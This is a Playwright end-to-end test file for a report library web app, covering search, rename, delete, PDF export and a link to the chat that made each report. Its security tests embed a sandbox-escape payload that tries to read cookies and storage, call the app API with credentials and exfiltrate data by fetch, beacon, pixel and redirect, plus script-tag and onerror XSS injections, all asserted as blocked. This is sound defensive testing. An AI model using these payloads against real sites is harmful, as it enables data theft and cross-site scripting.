import { createServer } from "node:http"
import type { AddressInfo } from "node:net"

import { frameHtml } from "@ktrader/reports/frame"
import { expect } from "@playwright/test"
import type { Locator, Page, Request } from "@playwright/test"

import type { Transcript, TurnSent } from "../lib/agent/conversation"
import { fakeSessions, placeOf } from "./agent-sessions"
import { fakeLibrary, TALK } from "./library-samples"
import {
  accessibilityProblems,
  SCHEMES,
  seen,
  statusBar,
  test,
  watched,
} from "./support"

/** The library of reports, one report in its isolated frame, and the pages before they are printed. */
const SHORT = "How the sample bot did this week"
const LONG = "The sample bot in December"
const WIDE = "Every trade of the sample bot"

const open = async (page: Page, path = "/library"): Promise<Locator> => {
  await page.goto(path)
  return seen(page.getByRole("main"))
}
const cards = (main: Locator) =>
  main.getByRole("list", { name: "Reports" }).getByRole("listitem")
const dialog = (page: Page) =>
  page.getByRole("dialog", { name: "Print or save as PDF" })
const coverBox = (page: Page) =>
  dialog(page).getByRole("checkbox", {
    name: "Cover page and table of contents",
  })
const picture = async (page: Page, name: string): Promise<void> => {
  if (!process.env.E2E_PICTURES) return
  await page.screenshot({
    path: `${process.env.E2E_PICTURES}/${test.info().project.name}-${name}.png`,
  })
}
const isNoWiderThanTheWindow = (page: Page) =>
  expect
    .poll(() =>
      page.evaluate(
        () => document.documentElement.scrollWidth - window.innerWidth
      )
    )
    .toBeLessThanOrEqual(0)

for (const colorScheme of SCHEMES)
  test(`lists the reports and narrows them, ${colorScheme}`, async ({
    page,
  }) => {
    await page.emulateMedia({ colorScheme })
    const { asked } = await fakeLibrary(page)
    const main = await open(page)
    await expect(cards(main).getByRole("heading")).toHaveText([
      LONG,
      SHORT,
      WIDE,
    ])
    await expect(cards(main).first()).toContainText("2 versions")
    await expect(main.getByText("3 reports")).toBeVisible()
    await isNoWiderThanTheWindow(page)
    // The pictures are there, and none is broken.
    for (const image of await main.locator("img").all()) {
      await image.scrollIntoViewIfNeeded()
      await expect
        .poll(() => image.evaluate((one: HTMLImageElement) => one.naturalWidth))
        .toBeGreaterThan(0)
    }
    await main.getByRole("heading", { level: 1 }).scrollIntoViewIfNeeded()
    expect(await accessibilityProblems(page)).toEqual([])
    await picture(page, `library-${colorScheme}`)

    await main.getByLabel("Search").fill("sample bot in december")
    await expect(cards(main)).toHaveCount(1)
    await main.getByLabel("Search").fill("nothing like it")
    await expect(main.getByText("No report fits")).toBeVisible()
    await main.getByLabel("Search").fill("")
    await main.getByLabel("Date").selectOption("Last 30 days")
    await expect(cards(main)).toHaveCount(2)
    await main.getByLabel("Date").selectOption("Any time")
    await main.getByLabel("Sort").selectOption("Oldest first")
    await expect(cards(main).first()).toContainText(WIDE)
    await main.getByLabel("Type").selectOption("Strategy")
    await expect
      .poll(() => asked.some((one) => one.includes("kind=strategy")))
      .toBe(true)
  })

test("says what will be there when there is nothing yet", async ({ page }) => {
  await fakeLibrary(page, { isEmpty: true })
  const main = await open(page)
  await expect(main.getByText("No reports yet")).toBeVisible()
  await expect(main.getByText(/Ask K Agent for one/)).toBeVisible()
  expect(await accessibilityProblems(page)).toEqual([])
  await picture(page, "library-empty")
})

for (const colorScheme of SCHEMES)
  test(`opens a report with its versions, ${colorScheme}`, async ({ page }) => {
    await page.emulateMedia({ colorScheme })
    await fakeLibrary(page)
    const main = await open(page)
    await cards(main).getByRole("link", { name: LONG }).click()
    await expect(page).toHaveURL(/\/library\/long$/)
    const report = page.frameLocator(`iframe[title="${LONG}"]`)
    await expect(report.getByRole("heading", { level: 1 })).toHaveText(LONG)
    await expect(report.locator("figure").first()).toBeVisible()
    await isNoWiderThanTheWindow(page)
    expect(await accessibilityProblems(page)).toEqual([])
    await picture(page, `report-${colorScheme}`)
    await seen(page.getByRole("main"))
      .getByLabel("Version")
      .selectOption({ index: 1 })
    await expect(report.locator("figure")).toHaveCount(0)
  })

test("renames and deletes, and asks before it deletes", async ({ page }) => {
  await fakeLibrary(page)
  const main = await open(page)
  const pick = async (title: string, entry: string): Promise<void> => {
    await main.getByRole("button", { name: `More for ${title}` }).click()
    await page.getByRole("menuitem", { name: entry }).click()
  }
  await pick(SHORT, "Rename")
  await page.getByRole("dialog").getByLabel("Name").fill("My week")
  await page.getByRole("button", { name: "Rename", exact: true }).click()
  await expect(cards(main).getByText("My week")).toBeVisible()

  await pick("My week", "Delete")
  await page.getByRole("button", { name: "Not now" }).click()
  await expect(cards(main)).toHaveCount(3)
  await pick("My week", "Delete")
  await expect(page.getByRole("dialog")).toContainText("cannot get it back")
  await page.getByRole("button", { name: "Delete the report" }).click()
  await expect(cards(main)).toHaveCount(2)

  await cards(main).getByRole("link", { name: WIDE }).click()
  await page.getByRole("button", { name: "Delete", exact: true }).click()
  await page.getByRole("button", { name: "Delete the report" }).click()
  await expect(page).toHaveURL(/\/library$/)
  await expect(cards(seen(page.getByRole("main")))).toHaveCount(1)
})

// The browser logs that a report had no answer, which `test` would take for a mistake.
watched("says so when a report is not there", async ({ page }) => {
  await fakeLibrary(page)
  await open(page, "/library/gone")
  await expect(page.getByText("This report is not here")).toBeVisible()
})

test("a long report has a cover and contents from the start, and the owner can take them away", async ({
  page,
}) => {
  await fakeLibrary(page)
  await open(page, "/library/long")
  await page.getByRole("button", { name: "Print or PDF" }).click()
  const pages = dialog(page)
    .frameLocator("iframe")
    .getByRole("img", { name: /^Page \d+ of/ })
  await expect(coverBox(page)).toBeChecked()
  const all = await pages.count()
  await expect(dialog(page).getByRole("status")).toHaveText(
    `${all} pages, or 5 without cover and contents`
  )
  await expect(pages.nth(1)).toContainText("Contents")
  await expect(pages.nth(1)).toContainText(`Page 2 of ${all}`)
  expect(await accessibilityProblems(page)).toEqual([])
  await picture(page, "export-long")

  await coverBox(page).click()
  await expect(coverBox(page)).not.toBeChecked()
  await expect(dialog(page).getByRole("status")).toHaveText("5 pages")
  await expect(
    dialog(page).getByRole("link", { name: "Download PDF" })
  ).toHaveAttribute("href", /version=2&paper=letter&turn=auto&cover=0&save=1$/)
  await dialog(page).getByLabel("Paper").selectOption("A4")
  // What the owner chose stays when something else changes.
  await expect(coverBox(page)).not.toBeChecked()
  const print = dialog(page).getByRole("link", { name: "Open to print" })
  await expect(print).toHaveAttribute("href", /paper=a4&turn=auto&cover=0$/)
  const begins = await print.evaluate(async (link: HTMLAnchorElement) => {
    const answer = await fetch(link.href)
    const bytes = new Uint8Array(await answer.arrayBuffer())
    return `${answer.headers.get("content-type")} ${String.fromCharCode(...bytes.subarray(0, 5))}`
  })
  expect(begins).toBe("application/pdf %PDF-")
})

test("a short report has none until the owner asks, and a wide one lies on its side", async ({
  page,
}) => {
  await fakeLibrary(page)
  await open(page, "/library/short")
  await page.getByRole("button", { name: "Print or PDF" }).click()
  await expect(dialog(page).getByRole("status")).toHaveText("1 page")
  await expect(coverBox(page)).not.toBeChecked()
  await picture(page, "export-short")
  await coverBox(page).click()
  await expect(dialog(page).getByRole("status")).toHaveText(
    "3 pages, or 1 without cover and contents"
  )

  await open(page, "/library/wide")
  await page.getByRole("button", { name: "Print or PDF" }).click()
  const first = dialog(page).frameLocator("iframe").getByRole("img").first()
  const size = await first.boundingBox()
  expect(size?.width ?? 0).toBeGreaterThan(size?.height ?? 0)
  await dialog(page)
    .getByLabel("Direction", { exact: true })
    .selectOption("Upright")
  await expect
    .poll(async () => {
      const box = await first.boundingBox()
      return (box?.height ?? 0) > (box?.width ?? 0)
    })
    .toBe(true)
})

const said = (events: TurnSent[]): Transcript["turns"] => [
  { id: "t1", askedTs: 1, message: "Make me a report of December", events },
]

test("leads to the conversation that a report came from, where its card leads back", async ({
  page,
}) => {
  await fakeLibrary(page)
  const turns = said([
    {
      type: "report",
      report: {
        ...{ id: "long", version: 2, title: LONG, kind: "performance" },
        ...{ period: "December 2026", madeTs: 1 },
      },
    },
    {
      ...{ type: "end", ok: true, text: "Your report is in the library." },
      ...{ costUsd: 0.01, models: ["maker/small"] },
    },
  ])
  await fakeSessions(page, {
    chats: {
      [TALK]: {
        before: [],
        earlier: 0,
        from: null,
        turns,
        place: placeOf(turns),
      },
    },
  })
  const main = await open(page)
  await main.getByRole("button", { name: `More for ${LONG}` }).click()
  await page.getByRole("menuitem", { name: "Open the conversation" }).click()
  const drawer = page.getByRole("dialog", { name: "K Agent" })
  await expect(drawer.getByText("Make me a report of December")).toBeVisible()
  const card = drawer.getByRole("link", { name: new RegExp(LONG) })
  await expect(card).toContainText("Version 2")
  await picture(page, "chat-card")
  await card.click()
  await expect(page).toHaveURL(/\/library\/long$/)
  await expect(drawer).toHaveCount(0)
  await expect(statusBar(page)).toBeVisible()
})

/** What a script that wants out of the frame would try. It writes down how far it came. */
const HOSTILE = `(async () => {
  const tries = {
    page: () => parent.document.title,
    frame: () => window.frameElement.ownerDocument.title,
    cookies: () => document.cookie,
    storage: () => localStorage.length,
    session: () => sessionStorage.length,
    leave: () => { top.location = "/bots"; return "left" },
    app: async () => (await fetch(APP + "/api/session")).status,
    change: async () => (await fetch(APP + "/api/capabilities/bots_list", { method: "POST", mode: "no-cors", credentials: "include", body: "{}" })).type,
    picture: () => new Promise((done, fail) => { const one = new Image(); one.onload = () => done("loaded"); one.onerror = () => fail(new Error("refused")); one.src = APP + "/icon.svg" }),
    outside: async () => (await fetch(OUTSIDE + "/fetch", { mode: "no-cors" })).type,
    beacon: () => { navigator.sendBeacon(OUTSIDE + "/beacon", "1"); throw new Error("It says yes even when the policy stops it. Only the server knows.") },
    pixel: () => new Promise((done, fail) => { const one = new Image(); one.onload = () => done("loaded"); one.onerror = () => fail(new Error("refused")); one.src = OUTSIDE + "/pixel" }),
    window: () => { if (!open("/bots")) throw new Error("refused"); return "opened" },
  }
  const came = []
  for (const [name, one] of Object.entries(tries))
    try { came.push(name + ": " + await one()) } catch { }
  document.body.textContent = "Tried all. Reached: " + (came.join(", ") || "nothing")
})()`

test.describe("a hostile script", () => {
  watched.use({ mustBlock: true })
  watched(
    "a script inside a report reaches nothing of the app and no network",
    async ({ page, baseURL }) => {
      await fakeLibrary(page)
      // A server of somebody else, which counts what reaches it.
      const arrived: string[] = []
      const outside = createServer((request, answer) => {
        arrived.push(request.url ?? "")
        answer.writeHead(200, { "Access-Control-Allow-Origin": "*" }).end("ok")
      })
      await new Promise<void>((done) => outside.listen(0, "127.0.0.1", done))
      const { port } = outside.address() as AddressInfo
      // It counts: a test of silence is worth nothing when nobody listens.
      await fetch(`http://127.0.0.1:${port}/listens`)
      expect(arrived).toEqual(["/listens"])
      const app = JSON.stringify(baseURL)
      // As if the template's own script were hostile: the only one that a report lets run at all.
      const html = frameHtml({
        ...{ title: LONG, css: "", body: "Not yet" },
        script: HOSTILE.replaceAll("APP", app).replaceAll(
          "OUTSIDE",
          JSON.stringify(`http://127.0.0.1:${port}`)
        ),
      })
      await page.route("**/api/artifacts/long?*", async (route) => {
        await route.fulfill({
          json: {
            ...{ version: 1, html },
            report: {
              ...{ id: "long", title: LONG, kind: "other", period: null },
              ...{ begins: "", createdTs: 1, updatedTs: 1, conversation: null },
              versions: [{ version: 1, madeTs: 1 }],
            },
          },
        })
      })
      await open(page, "/library/long")
      // Chromium names a picture that the policy stops as a request, and ends it with "csp".
      const ends: string[] = []
      const answered: string[] = []
      const isFromTheReport = (request: Request) =>
        request.frame() !== page.mainFrame()
      page.on("requestfailed", (request) => {
        if (isFromTheReport(request))
          ends.push(
            `${request.failure()?.errorText}: ${request.method()} ${new URL(request.url()).pathname}`
          )
      })
      page.on("requestfinished", (request) => {
        if (isFromTheReport(request)) answered.push(request.url())
      })
      page.on("response", (response) => {
        if (isFromTheReport(response.request()))
          answered.push(new URL(response.url()).pathname)
      })
      await page.evaluate(() => localStorage.setItem("a-secret", "1"))
      const frame = page.frameLocator(`iframe[title="${LONG}"]`)
      await expect(frame.getByText("Tried all.")).toHaveText(
        "Tried all. Reached: nothing"
      )
      // The browser itself tells the app what its policy stopped, which the script can neither
      // write nor read. Once these are in, nothing of before is still under way.
      const isReport = (end: string) => end.endsWith(" /api/session/csp")
      await expect
        .poll(() => ends.filter(isReport).length)
        .toBeGreaterThanOrEqual(3)
      expect(ends.filter((end) => !isReport(end))).toEqual([
        "csp: GET /icon.svg",
        "csp: GET /pixel",
      ])
      // What was under way before this one would be there by now.
      await fetch(`http://127.0.0.1:${port}/ends`)
      expect(arrived).toEqual(["/listens", "/ends"])
      expect(answered.filter((one) => one !== "/api/session/csp")).toEqual([])
      outside.close()
      await expect(page).toHaveURL(/\/library\/long$/)
    }
  )
  // Neither the sandbox nor the report's own policy holds a frame back from another address,
  // which could carry what stands in the report. `frame-src` of the page does.
  watched(
    "a script inside a report cannot take its frame, and what it knows, to another site",
    async ({ page, blocked }) => {
      await fakeLibrary(page)
      const arrived: string[] = []
      const outside = createServer((request, answer) => {
        arrived.push(request.url ?? "")
        answer.end("ok")
      })
      await new Promise<void>((done) => outside.listen(0, "127.0.0.1", done))
      const { port } = outside.address() as AddressInfo
      const html = frameHtml({
        ...{ title: LONG, css: "", body: "Not yet" },
        script: `location.href = "http://127.0.0.1:${port}/?" + encodeURIComponent(document.title)`,
      })
      await page.route("**/api/artifacts/long?*", (route) =>
        route.fulfill({
          json: {
            ...{ version: 1, html },
            report: {
              ...{ id: "long", title: LONG, kind: "other", period: null },
              ...{ begins: "", createdTs: 1, updatedTs: 1, conversation: null },
              versions: [{ version: 1, madeTs: 1 }],
            },
          },
        })
      )
      await open(page, "/library/long")
      await expect
        .poll(() => blocked.some((one) => one.includes(`:${port}`)))
        .toBe(true)
      await fetch(`http://127.0.0.1:${port}/ends`)
      expect(arrived).toEqual(["/ends"])
      outside.close()
    }
  )
})

watched(
  "a script that came in with the words of a report does not run",
  async ({ page }) => {
    await fakeLibrary(page)
    const html = frameHtml({
      ...{ title: LONG, css: "" },
      // The template writes no such thing: all text is escaped. This is the lock behind it.
      body: `<p id="it">Untouched</p><script>it.textContent = "Ran"</script><img src="data:," onerror="it.textContent = 'Ran'">`,
    })
    await page.route("**/api/artifacts/long?*", (route) =>
      route.fulfill({
        json: {
          ...{ version: 1, html },
          report: {
            ...{ id: "long", title: LONG, kind: "other", period: null },
            ...{ begins: "", createdTs: 1, updatedTs: 1, conversation: null },
            versions: [{ version: 1, madeTs: 1 }],
          },
        },
      })
    )
    await open(page, "/library/long")
    const text = page.frameLocator(`iframe[title="${LONG}"]`).locator("#it")
    await expect(text).toHaveText("Untouched")
    await expect(page.locator("iframe")).toHaveAttribute(
      "sandbox",
      "allow-scripts allow-downloads"
    )
  }
)
